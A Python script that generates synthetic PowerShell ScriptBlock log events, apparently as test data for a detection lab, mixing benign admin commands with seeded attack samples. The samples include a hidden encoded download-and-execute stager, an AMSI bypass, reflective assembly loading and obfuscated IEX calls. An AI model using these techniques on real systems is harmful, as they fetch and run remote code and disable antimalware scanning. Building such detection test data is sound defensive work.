"""Generates fake PowerShell ScriptBlock (4104) style events. All hosts, users and IPs are lab values."""
import base64, json, random
from pathlib import Path

random.seed(13)
ev = []


def add(ts, host, user, parent, script):
    ev.append({"ts": ts, "host": host, "user": user, "event_id": 4104, "parent": parent, "script": script})


def b64(s):
    return base64.b64encode(s.encode("utf-16le")).decode()


benign = ["Get-Process | Sort-Object CPU -Descending | Select-Object -First 5",
          "Get-ChildItem C:\\Reports -Filter *.csv | Measure-Object Length -Sum",
          "Import-Module ActiveDirectory; Get-ADUser -Identity labuser01 -Properties LastLogonDate",
          "Get-Service | Where-Object {$_.Status -eq 'Stopped'} | Format-Table Name",
          "Test-NetConnection 10.10.1.5 -Port 443",
          "$ErrorActionPreference='Stop'; Copy-Item C:\\Backup\\*.bak D:\\Archive -Force"]
for i in range(40):
    add(f"2026-12-10T{9+i//8:02d}:{(i*7)%60:02d}:00Z", random.choice(["LAB-WS01", "LAB-WS02", "LAB-SRV01"]),
        random.choice(["labadmin", "labuser01"]), random.choice(["explorer.exe", "powershell.exe", "svchost.exe"]),
        random.choice(benign))

# LAB-WS05: word macro -> encoded stager -> AMSI string -> reflective load (fake, harmless strings)
add("2026-12-10T14:02:10Z", "LAB-WS05", "labuser05", "winword.exe",
    "powershell -nop -w hidden -enc " + b64("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')"))
add("2026-12-10T14:02:14Z", "LAB-WS05", "labuser05", "powershell.exe",
    "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)")
add("2026-12-10T14:03:01Z", "LAB-WS05", "labuser05", "powershell.exe",
    "$b=[System.Convert]::FromBase64String('TFNFTEFCLU5PVC1SRUFM'); [System.Reflection.Assembly]::Load($b) | Out-Null")

# LAB-WS07: heavy obfuscation only (no download)
add("2026-12-10T16:20:00Z", "LAB-WS07", "labuser07", "cmd.exe",
    "&('I'+'E'+'X') (\"{2}{0}{1}\" -f 'ost lab','-test','Write-H'); $x=-join (72,101,108,108,111|%{[char]$_}); .('{1}{0}' -f 'ex','i') $x")
add("2026-12-10T16:20:30Z", "LAB-WS07", "labuser07", "cmd.exe",
    "(('{0}{1}' -f 'Get-Pro','cess'))|&('I'+'EX'); $a='Inv'+'oke'+'-Ex'+'pression'; & $a 'Get-Date'")

# LAB-SRV01: admin script with a download (benign-ish, single signal)
add("2026-12-10T11:00:00Z", "LAB-SRV01", "labadmin", "powershell.exe",
    "Invoke-WebRequest -Uri https://198.51.100.20/tools/agent.msi -OutFile C:\\Temp\\agent.msi")

# LAB-WS09: encoded command containing another encoded layer
inner = b64("Write-Host 'lab layer 2'; Start-Sleep 1")
add("2026-12-10T18:45:00Z", "LAB-WS09", "labuser09", "wmiprvse.exe",
    "powershell.exe -ExecutionPolicy Bypass -EncodedCommand " + b64("powershell -enc " + inner))

ev.sort(key=lambda e: e["ts"])
Path("samples").mkdir(exist_ok=True)
with open("samples/scriptblock_events.jsonl", "w") as f:
    for e in ev:
        f.write(json.dumps(e) + "\n")
print(len(ev), "events")
